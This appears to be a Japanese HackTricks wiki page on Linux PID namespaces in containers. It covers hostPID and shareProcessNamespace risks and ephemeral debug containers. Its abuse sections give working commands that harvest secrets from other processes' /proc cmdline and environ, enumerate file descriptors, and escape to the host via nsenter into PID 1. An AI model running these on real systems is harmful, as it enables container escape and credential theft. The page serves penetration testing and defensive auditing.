# <span class="translation-source-anchor" id="pid-namespace"></span>PID名前空間

{{#include ../../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>概要

PID名前空間は、プロセスの番号付け方法と、どのプロセスが見えるかを制御します。そのため、コンテナは実際のマシンではないにもかかわらず、独自のPID 1を持つことができます。名前空間内では、ワークロードからはローカルなプロセスツリーがあるように見えます。名前空間の外では、ホストから実際のホストPIDとプロセス全体の状況が引き続き見えます。<sup>[[3]](#references)</sup>

セキュリティの観点からPID名前空間が重要なのは、プロセスの可視性に価値があるためです。ワークロードからホストプロセスが見えると、サービス名、コマンドライン引数、プロセス引数に渡されたシークレット、`/proc`を通じて得られる環境由来の状態、そして名前空間への移行先となり得る対象を把握できる可能性があります。さらに、適切な条件下でシグナルを送信したりptraceを使用したりするなど、プロセスを見られるだけにとどまらないことが可能なら、問題ははるかに深刻になります。

## <span class="translation-source-anchor" id="operation"></span>動作

新しいPID名前空間では、独自の内部プロセス番号付けが始まります。その中で最初に作成されたプロセスは、名前空間から見るとPID 1になります。そのため、孤児プロセスの子の処理やシグナル動作に関して、initに似た特別なセマンティクスも適用されます。これにより、コンテナ内のinitプロセスやゾンビプロセスの回収にまつわるさまざまな特異な挙動や、小さなinitラッパーがコンテナで使われることがある理由を説明できます。<sup>[[3]](#references)</sup>

PID名前空間は階層を形成します。祖先の名前空間にいるプロセスは、その祖先で割り当てられたPIDを使って子孫のプロセスを指定できますが、子孫から通常のPIDベースのシステムコールで祖先側だけに属するタスクを指定したり、`setns()`で祖先のPID名前空間へ移行したりすることはできません。子孫に意図的に公開された、祖先が所有するprocfsからは、祖先側のプロセスビューが漏れる可能性があります。また、`setns()`でPID名前空間に参加しても、変更されるのは呼び出し元自身ではなく**今後作成される子プロセス**の名前空間です。そのため、ツールは参加後にforkします。procfsのマウントは、マウントしたプロセスのPIDビューを保持します。そのため、`unshare(CLONE_NEWPID)`の後に新しいprocfsを作成することは、見た目だけの問題ではなく、セキュリティ上重要です。<sup>[[3]](#references)</sup>

重要なセキュリティ上の教訓は、プロセスからは自身のPIDツリーしか見えず隔離されているように見えても、その隔離は意図的に取り除けるということです。Dockerでは`--pid=host`でこれを設定でき、Kubernetesでは`hostPID: true`で設定できます。コンテナがホストのPID名前空間に参加すると、ワークロードからホストプロセスを直接見られるようになり、その後のさまざまな攻撃経路が現実味を帯びます。

## <span class="translation-source-anchor" id="lab"></span>実習

PID名前空間を手動で作成するには、次のようにします。

```bash
sudo unshare --pid --fork --mount-proc bash
ps -ef
echo $$
```

シェルからは、専用のプロセスビューが見えるようになります。`--mount-proc`フラグは重要です。新しいPID名前空間に対応するprocfsインスタンスをマウントし、内部から見たプロセス一覧に一貫性を持たせるためです。<sup>[[3]](#references)</sup>

コンテナの挙動を比較するには、次のようにします。

```bash
docker run --rm debian:stable-slim ps -ef
docker run --rm --pid=host debian:stable-slim ps -ef | head
```

違いはすぐに分かり、理解しやすいため、読者にとって最初の演習に適しています。

## <span class="translation-source-anchor" id="runtime-usage"></span>ランタイムでの利用

Docker、Podman、containerd、CRI-Oの通常のコンテナには、それぞれ独自のPID名前空間が割り当てられます。Kubernetesのコンテナは通常、個別のPIDビューを持ちます。`shareProcessNamespace: true`を指定すると、意図的にPod全体で1つのビューが作られます。<sup>[[4]](#references)</sup>一方、`hostPID: true`はノードのPID名前空間を選択します。LXC/Incus環境も同じカーネル機能を利用しますが、システムコンテナのユースケースでは、プロセスツリーがより複雑になり、デバッグ時に近道を選びやすくなることがあります。

どの環境でも同じ原則が当てはまります。ランタイムがPID名前空間を分離しないことを選んだのであれば、それはコンテナの境界を意図的に弱めているということです。

## <span class="translation-source-anchor" id="misconfigurations"></span>設定ミス

典型的な設定ミスは、ホストのPID名前空間を共有することです。デバッグ、監視、サービス管理の利便性を理由に正当化されることがよくありますが、常に重要なセキュリティ上の例外として扱うべきです。コンテナからホストプロセスに対する直接的な書き込み手段がなくても、可視性だけでシステムについて多くの情報が明らかになることがあります。`CAP_SYS_PTRACE`のようなケイパビリティや、procfsへの有用なアクセスが加わると、リスクは大幅に高まります。

もう1つの誤りは、ワークロードがデフォルトではホストプロセスを終了させたりptraceしたりできないため、ホストのPID名前空間を共有しても無害だと思い込むことです。この結論は、プロセスの列挙に価値があること、名前空間への参加対象が利用可能であること、そしてPIDの可視性が他の弱められた制御と組み合わさることを見落としています。

### <span class="translation-source-anchor" id="kubernetes-pod-wide-process-sharing"></span>KubernetesにおけるPod全体でのプロセス共有

`shareProcessNamespace: true`は`hostPID`とは異なり、ノードのプロセスではなく、同じPod内にある**他のコンテナのプロセス**を見えるようにします。侵害されたサイドカーやデバッグ用コンテナは、procfsのアクセスチェックが許す範囲で、兄弟コンテナのコマンドラインや環境データを列挙したり、資格情報が許せばシグナルを送信したり、`/proc/<pid>/root`を通じて兄弟コンテナのファイルシステムをたどったりできます。Kubernetesは、コマンドラインや環境変数のシークレット、およびコンテナのファイルシステムが、該当するUnixのアクセス許可だけで保護されることになると明示的に警告しています。<sup>[[4]](#references)</sup>

クラスター側で確認するとよい項目：

```bash
kubectl get pods -A -o json | jq -r '
  .items[] |
  select(.spec.hostPID == true or .spec.shareProcessNamespace == true) |
  [.metadata.namespace,.metadata.name,
   (.spec.hostPID // false),(.spec.shareProcessNamespace // false)] | @tsv'
```

Pod全体でPID名前空間を共有するPod内の侵害されたコンテナから、可視性がそのまま読み取り可能性を意味すると決めつけず、まず実際にアクセスできるかを確認します：<sup>[[4]](#references)</sup>

```bash
victim=$(ps -eo pid,args | awk '/[n]ginx|[j]ava|[p]ython/{print $1; exit}')
[ -n "$victim" ] || { echo "No candidate process found"; exit 1; }
tr '\0' ' ' < "/proc/$victim/cmdline" 2>/dev/null; echo
tr '\0' '\n' < "/proc/$victim/environ" 2>/dev/null | sed -n '1,20p'
find "/proc/$victim/root/run/secrets" -maxdepth 2 -type f -ls 2>/dev/null
```

### <span class="translation-source-anchor" id="targeted-ephemeral-containers-in-an-existing-kubernetes-pod"></span>既存のKubernetes Podへの対象指定付きエフェメラルコンテナ

`pods/ephemeralcontainers`の変更が許可されたKubernetes IDは、`shareProcessNamespace`が設定されていなくても、実行中のPodにデバッガーを追加できます。`--target`を指定すると、ランタイムが名前空間の対象指定をサポートしている場合、デバッガーは指定されたコンテナのプロセス名前空間に参加します。これによって対象コンテナのプロセスビューが得られますが、ノードのホストPID名前空間にはアクセスできません。<sup>[[5]](#references)</sup>

APIは別個のサブリソースを使用するため、通常のPod書き込み権限でカバーされると思い込まず、`patch`/`update`の権限を確認してください。<sup>[[6]](#references)</sup>

認可された名前空間内のPodとコンテナを対象に、対象指定のビューを確認します：<sup>[[5]](#references)[[6]](#references)</sup>

```bash
ns=default; pod=myapp; container=app
kubectl auth can-i get pods -n "$ns"
kubectl auth can-i patch pods/ephemeralcontainers -n "$ns"
kubectl auth can-i update pods/ephemeralcontainers -n "$ns"
kubectl auth can-i create pods/attach -n "$ns"
kubectl -n "$ns" debug -it "pod/$pod" --image=busybox:1.36 --target="$container" -- sh
# In the debug shell: verify the target processes are actually visible.
ps -ef
```

ランタイムが対象指定を実装していない場合、デバッガーの起動に失敗するか、分離されたPID名前空間にとどまることがあります。<sup>[[5]](#references)</sup>対象指定が機能する場合は、[KubernetesにおけるPod全体でのプロセス共有](#kubernetes-pod-wide-process-sharing)の確認手順を使って、`/proc/<pid>`へのアクセスをテストします。可視であることは、対象の秘密を読んだり、対象にシグナルを送ったりする許可を意味しません: Unix認証情報とprocfsのアクセスチェックは引き続き適用されます。<sup>[[4]](#references)[[8]](#references)</sup> Pod Security Standardsは、エフェメラルコンテナの特権設定も制限します。<sup>[[7]](#references)</sup>

## <span class="translation-source-anchor" id="abuse"></span>悪用

ホストのPID名前空間が共有されている場合、攻撃者はホストプロセスを調べ、プロセス引数を収集し、関心のあるサービスを特定し、`nsenter`の候補PIDを見つけたり、プロセスの可視性とptrace関連の権限を組み合わせて、ホストや隣接するワークロードに干渉したりする可能性があります。場合によっては、適切な長時間実行プロセスを見つけるだけで、その後の攻撃計画を大きく変えられます。

最初に行うべき実践的な手順は、ホストプロセスが本当に見えていることを確認することです:

```bash
readlink /proc/self/ns/pid
ps -ef | head -n 50
ls /proc | grep '^[0-9]' | head -n 20
```

ホストPIDが見えるようになると、プロセス引数や名前空間への侵入先が、最も有用な情報源となることがよくあります:

```bash
for p in 1 $(pgrep -n systemd 2>/dev/null) $(pgrep -n dockerd 2>/dev/null); do
  echo "PID=$p"
  tr '\0' ' ' < /proc/$p/cmdline 2>/dev/null; echo
done
```

`nsenter`が利用可能で、十分な権限がある場合は、可視のホストプロセスを名前空間間のブリッジとして使えるか確認します:

```bash
which nsenter
nsenter -t 1 -m -u -n -i -p sh 2>/dev/null || echo "nsenter blocked"
```

名前空間への侵入が阻止されても、ホストPIDの共有には、サービス構成、ランタイムコンポーネント、次に標的とする特権プロセスの候補が明らかになるため、すでに価値があります。PIDが見えるだけでは、シグナル送信、トレース、機密情報を含む`/proc/<pid>`エントリの読み取り、対象の他の名前空間への参加は**許可されません**。認証情報、ダンプ可能性、対象の名前空間を所有するユーザー名前空間内のケーパビリティ、Yama/LSMポリシー、およびseccompも引き続き重要です。<sup>[[3]](#references)</sup>プロセスインジェクションの例については、[CAP_SYS_PTRACE](../../../../interesting-files-permissions/linux-capabilities.md#cap_sys_ptrace)を参照してください。

ホストPIDが見えることで、ファイルディスクリプタの悪用も現実味を帯びます。特権を持つホストプロセスや隣接するワークロードが機密ファイルまたはソケットを開いている場合、攻撃者は`/proc/<pid>/fd/`を調べ、ptrace形式のチェック、所有権、procfsのマウントオプション、オブジェクトの種類、対象サービスのモデルに応じて、基礎となるオブジェクトにアクセスできる可能性があります。FDのシンボリックリンクが見えるだけでは、それを開けるとは限りません。また、ソケットはその`/proc/<pid>/fd/N`シンボリックリンクを開くだけでは複製できません。独立したプリミティブである`pidfd_getfd()`とその認可チェックについては、[Linux ptrace終了競合を利用したpidfd FD窃取](../../../../main-system-information/kernel-lpe-cves/linux-ptrace-exit-race-pidfd_getfd-fd-theft.md)を参照してください。<sup>[[3]](#references)</sup>

```bash
for fd_dir in /proc/[0-9]*/fd; do
  ls -l "$fd_dir" 2>/dev/null | sed "s|^|$fd_dir -> |"
done
grep " /proc " /proc/mounts
```

これらのコマンドが役立つのは、`hidepid=1`または`hidepid=2`によってプロセス間の可視性が低下しているかどうかや、開いている秘密ファイル、ログ、Unixソケットなど、明らかに興味深いディスクリプタがそもそも見えるかどうかを確認できるためです。

### <span class="translation-source-anchor" id="full-example-host-pid--nsenter"></span>完全な例: ホストPID + `nsenter`

プロセスがホストの名前空間に参加し、ホストプロセスのルートを採用するために必要なケーパビリティを持っていれば、ホストPIDの共有によってホストからの脱出が可能になる場合があります。後者には`nsenter --root`（`-r`）が必要です: マウント名前空間を変更するだけでは、呼び出し元のルートディレクトリは変わりません。<sup>[[9]](#references)</sup>`/proc/1/root`へのアクセスにはptraceの読み取りチェックが適用されます。一方、ルートの変更には、呼び出し元のユーザー名前空間における`CAP_SYS_CHROOT`が必要です。<sup>[[8]](#references)[[10]](#references)</sup>

```bash
ps -ef | head -n 50
capsh --print | grep -E 'cap_sys_admin|cap_sys_chroot'
nsenter -t 1 -m -u -n -i -p -r -W / -- /bin/sh
```

コマンドが成功すると、新しいシェルはホストのマウント、UTS、ネットワーク、IPC、PID名前空間と、PID 1のルートファイルシステムを使用します。PIDが見えるだけでホストの権限が得られたと思い込まず、実効IDとアクセス権を確認してください。<sup>[[9]](#references)</sup>

`nsenter`自体がなくても、ホストのファイルシステムがマウントされていれば、ホスト側のバイナリを使って同じ結果を得られる場合があります:

```bash
/host/usr/bin/nsenter -t 1 -m -u -n -i -p -r -W / -- /bin/sh 2>/dev/null
```

### <span class="translation-source-anchor" id="recent-runtime-notes"></span>最近のランタイムに関する注意事項

PID 名前空間に関係する攻撃の中には、従来型の`hostPID: true`の設定ミスではなく、コンテナーのセットアップ中に procfs の保護を適用する方法に関するランタイム実装のバグを悪用するものもあります。

#### <span class="translation-source-anchor" id="maskedpaths-race-to-host-procfs"></span>`maskedPaths`の競合によるホスト procfs へのアクセス

脆弱なバージョンの`runc`では、コンテナーイメージまたは`runc exec`のワークロードを制御できる攻撃者が、コンテナー側の`/dev/null`を`/proc/sys/kernel/core_pattern`などの機密性の高い procfs パスへのシンボリックリンクに置き換え、マスキング処理との競合を引き起こすことができました。競合に成功すると、マスク対象パスへのバインドマウントが誤ったターゲットに適用され、新しいコンテナーからホスト全体に関わる procfs の設定項目にアクセスできる可能性がありました。<sup>[[1]](#references)</sup>

確認に役立つコマンド:

```bash
jq '.linux.maskedPaths' config.json 2>/dev/null
```

最終的な影響が、procfs を直接公開した場合と同じになる可能性があるため、これは重要です。書き込み可能な`core_pattern`または`sysrq-trigger`を通じて、ホスト上でのコード実行やサービス拒否につながるおそれがあります。専用の[マスク対象パス](../masked-paths.md)と[機密性の高いホストマウント](../../sensitive-host-mounts.md)のページでは、ここで重複して説明せずに、procfs の一般的な攻撃対象領域を取り上げています。

#### <span class="translation-source-anchor" id="namespace-injection-with-insject"></span>`insject`による名前空間への注入

`insject`などの名前空間注入ツールは、PID 名前空間とのやり取りにおいて、プロセスの作成前に必ずしも対象の名前空間へ入る必要がないことを示しています。ヘルパーは後からアタッチし、`setns()`を使って、対象の PID 空間を認識できる状態を保ったまま実行できます。<sup>[[2]](#references)</sup>

```bash
sudo insject -S -p $(pidof containerd-shim) -- bash -lc 'readlink /proc/self/ns/pid && ps -ef'
```

この種の手法が主に重要になるのは、ランタイムによるワークロードの初期化後に名前空間のコンテキストへ参加する必要がある、高度なデバッグ、攻撃用ツール、侵害後のワークフローです。

### <span class="translation-source-anchor" id="related-fd-abuse-patterns"></span>関連するファイル記述子の悪用パターン

ホストの PID が見える場合、明示的に挙げておくべきパターンが2つあります。1つ目は、`O_CLOEXEC`が設定されていなかったために、特権プロセスが`execve()`をまたいで機密性の高いファイル記述子を開いたままにする場合です。2つ目は、サービスが Unix ソケット経由で`SCM_RIGHTS`を使ってファイル記述子を渡す場合です。どちらの場合も、注目すべき対象はもはやパス名ではなく、低い権限のプロセスが継承または受信する可能性のある、すでに開かれたハンドルです。

コンテナー環境でこれが重要なのは、パス自体にはコンテナーファイルシステムから直接アクセスできなくても、そのハンドルが`docker.sock`、特権ログ、ホスト上の秘密情報を含むファイル、またはその他の価値の高いオブジェクトを指している可能性があるためです。

## <span class="translation-source-anchor" id="checks"></span>確認項目

これらのコマンドの目的は、プロセスがプライベートな PID ビューを持っているのか、それともすでにはるかに広範なプロセスの状況を列挙できるのかを確認することです。

```bash
readlink /proc/self/ns/{pid,pid_for_children,user,mnt}
grep -E '^(Name|Pid|PPid|NSpid|Uid|Gid|TracerPid):' /proc/self/status
ps -ef | head
findmnt -no TARGET,FSTYPE,OPTIONS /proc
cat /proc/sys/kernel/yama/ptrace_scope 2>/dev/null
capsh --print 2>/dev/null | grep -E 'Current:|Bounding'
```

ここで注目すべき点:<sup>[[3]](#references)</sup>

- プロセス一覧に明らかなホストサービスが含まれている場合、ホストの PID 共有はすでに有効になっている可能性が高いです。
- コンテナー内だけの小さなプロセスツリーしか見えないのが通常の状態です。`systemd`、`dockerd`、または無関係なデーモンが見えるのは通常ではありません。
- `NSpid`から、入れ子になった名前空間をまたぐ PID マッピングを確認できます。左端の値は procfs マウントに関連付けられた PID 名前空間における値で、その後に、順次入れ子になった名前空間の値が続きます。
- `readlink /proc/self/ns/pid`だけでは`hostPID`かどうかを証明できません。分離されたコンテナーにも有効な PID 名前空間 inode があるためです。プロセス一覧、procfs マウント、ランタイム設定、および入手可能であればホスト側の名前空間 inode と照合してください。
- ホストの PID が見えるようになると、読み取り専用のプロセス情報でさえ、有用な偵察情報になります。

ホストとの PID 共有を有効にして実行されているコンテナを見つけた場合、単なる見た目の違いとして扱わないでください。ワークロードが何を観察し、場合によっては何に影響を及ぼせるかが大きく変わります。





## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [runc セキュリティ勧告：マウント競合状態による「masked path」悪用を介したコンテナ脱出（CVE-2025-31133）](https://github.com/opencontainers/runc/security/advisories/GHSA-9493-h29p-rfm2)
- [2] [ツールのリリース – insject：Linux 名前空間インジェクター](https://www.nccgroup.com/research-blog/tool-release-insject-a-linux-namespace-injector/)
- [3] [Linux man-pages 6.19 書籍](https://www.kernel.org/pub/linux/docs/man-pages/book/man-pages-6.19.pdf)
- [4] [Pod 内のコンテナ間でプロセス名前空間を共有する](https://kubernetes.io/docs/tasks/configure-pod-container/share-process-namespace/)
- [5] [実行中の Pod をデバッグする](https://kubernetes.io/docs/tasks/debug/debug-application/debug-running-pod/)
- [6] [エフェメラルコンテナ KEP](https://www.kubernetes.dev/resources/keps/277/)
- [7] [Pod セキュリティ標準](https://kubernetes.io/docs/concepts/security/pod-security-standards/)
- [8] [proc_pid_root(5)](https://man7.org/linux/man-pages/man5/proc_pid_root.5.html)
- [9] [nsenter(1)](https://man7.org/linux/man-pages/man1/nsenter.1.html)
- [10] [chroot(2)](https://man7.org/linux/man-pages/man2/chroot.2.html)
{{#include ../../../../../banners/hacktricks-training.md}}
